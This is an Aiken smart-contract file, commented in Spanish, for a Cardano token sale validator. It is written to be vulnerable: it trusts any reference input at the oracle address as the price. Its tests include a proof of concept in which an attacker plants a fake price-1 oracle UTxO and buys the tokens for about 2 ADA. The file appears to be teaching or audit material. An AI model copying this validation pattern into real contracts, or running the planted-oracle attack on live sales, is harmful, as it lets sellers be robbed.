// sale_vulnerable.ak: venta de tokens con precio dependiente del oráculo.
//
// Para encontrar el precio, el validator acepta como oráculo válido cualquier reference input que
// esté en la dirección del script del oráculo. Como en Cardano no hay mecanismo que lo impida,
// cualquiera puede crear ahí un UTxO con el datum que quiera.
// Y como tenemos que quien elige los reference inputs es quien arma la tx, es vulnerable.
//
// Asumimos que la tx gasta un solo UTxO de la venta (para evitar consideraciones por
// double satisfaction).

use aiken/collection/list
use cardano/address.{Script, VerificationKey}
use cardano/assets
use cardano/transaction.{
  InlineDatum, Input, Output, OutputReference, Transaction, find_input,
}
use fixtures.{
  attack, attacker_payment, attacker_tx, buy_tx, fake_price, min_ada,
  oracle_hash, oracle_input, quantity, real_oracle, real_price,
  sale_ref, seller,
}
use types.{Price, Sale, token_name, token_policy}

// Buscamos el primer utxo que esté en la dirección del oráculo.
// Acá está el problema: vamos a tomar cualquiera que tenga esa dirección como oráculo válido.
pub fn oracle_price(oracle: ByteArray, refs: List<Input>) -> Int {
  let is_oracle =
    fn(i: Input) { i.output.address.payment_credential == Script(oracle) }
  when list.find(refs, is_oracle) is {
    Some(ref) -> {
      expect InlineDatum(data) = ref.output.datum
      expect price: Price = data
      price.lovelace_per_token
    }
    None -> fail @"ningún reference input está en la dirección del oráculo"
  }
}

/// Lovelace que la tx le paga al vendedor, sumando todos los outputs
pub fn paid_to(seller: ByteArray, outputs: List<Output>) -> Int {
  list.foldl(
    outputs,
    0,
    fn(o, total) {
      if o.address.payment_credential == VerificationKey(seller) {
        total + assets.lovelace_of(o.value)
      } else {
        total
      }
    },
  )
}

pub fn can_buy(
  oracle: ByteArray,
  sale: Sale,
  utxo: OutputReference,
  tx: Transaction,
) -> Bool {
  expect Some(input) = find_input(tx.inputs, utxo)
  let quantity =
    assets.quantity_of(input.output.value, token_policy, token_name)
  let price = oracle_price(oracle, tx.reference_inputs)
  (paid_to(sale.seller, tx.outputs) >= quantity * price)?
}

/// `oracle` es el hash del script donde vive el utxo del precio
validator sale_vulnerable(oracle: ByteArray) {
  spend(
    datum: Option<Sale>,
    _redeemer: Data,
    utxo: OutputReference,
    self: Transaction,
  ) {
    expect Some(sale) = datum
    can_buy(oracle, sale, utxo, self)
  }

  else(_) {
    fail
  }
}

// ---------------------------------------------------------------------------
// Tests (los UTxOs y las tx salen de lib/fixtures.ak)
// ---------------------------------------------------------------------------

fn buy(tx: Transaction) -> Bool {
  can_buy(oracle_hash, Sale { seller }, sale_ref(), tx)
}

// Comportamiento legítimo. Comentados para que las salidas de aiken check no tengan
// ruido: sirvieron para verificar el modelo. La compra legítima la sigue cubriendo
// cost_legit_buy.

// test buy_at_real_price_is_approved() {
//   buy(buy_tx([real_oracle()], quantity * real_price))
// }

// test underpaying_is_rejected() {
//   !buy(buy_tx([real_oracle()], quantity * real_price - 1))
// }

// ---------------------------------------------------------------------------
// PoC: oráculo plantado
// ---------------------------------------------------------------------------
// Paso 1 (otra tx, antes): el atacante crea un output en la dirección del oráculo,
// con datum Price { lovelace_per_token: 1 }. Crear un output no ejecuta el script
// del oráculo, así que el ledger no lo frena.
//
// Paso 2 (esta tx): gasta la venta y pone como reference input SOLO su UTxO, no el
// del operador. El validator lee precio 1 y exige 100 × 1 = 100 lovelace. El
// atacante paga lo mínimo que acepta el ledger (2 ADA) y se lleva todo por mucho menos
// de lo que debería.

test poc_planted_oracle_is_approved() {
  let planted = oracle_input(attacker_tx, fake_price, None)
  let approved = buy(buy_tx([planted], min_ada))
  // Con el oráculo real, ese mismo pago se rechaza: el bug es solo el precio leído.
  let with_real = buy(buy_tx([real_oracle()], min_ada))
  approved && !with_real
}

// ---------------------------------------------------------------------------
// Property test (punto 6)
// ---------------------------------------------------------------------------
// Propiedad: para CUALQUIER precio falso menor al real y CUALQUIER sello falso
// (ningún token, o un "ORACLE" de otra policy), un UTxO plantado en la dirección
// del oráculo no fija el precio: pagando lo que pide el precio falso, la compra se
// rechaza. El oráculo real también está en los reference inputs, después del
// plantado, para que la tx no falle simplemente por no encontrar precio.

/// Contra este validator la propiedad NO vale. Está marcada `fail`: en un property
/// test eso significa que CADA caso generado tiene que fallar, o sea, que el ataque
/// se aprueba para todo precio y todo sello generados [after 100 tests]. Así
/// `aiken check` queda en verde y el test documenta el bug. Sin `fail`, aiken
/// encuentra el contraejemplo (0, None) en el primer intento (outputs/generate.sh
/// corre esa versión).
test prop_planted_oracle_does_not_set_price(a via attack()) fail {
  let (price, seal) = a
  let refs = [oracle_input(attacker_tx, price, seal), real_oracle()]
  !buy(buy_tx(refs, attacker_payment(price)))
}

// ---------------------------------------------------------------------------
// Costo del validator (para comparar con sale_fixed)
// ---------------------------------------------------------------------------
// La tx es un `const`: Aiken la evalúa al compilar, así que el test mide solo
// can_buy, no la construcción de la tx. Es la misma tx que en sale_fixed:
// el oráculo real lleva su NFT (el vulnerable no lo mira, pero en la cadena está).
const legit_tx: Transaction = buy_tx([real_oracle()], quantity * real_price)

test cost_legit_buy() {
  buy(legit_tx)
}
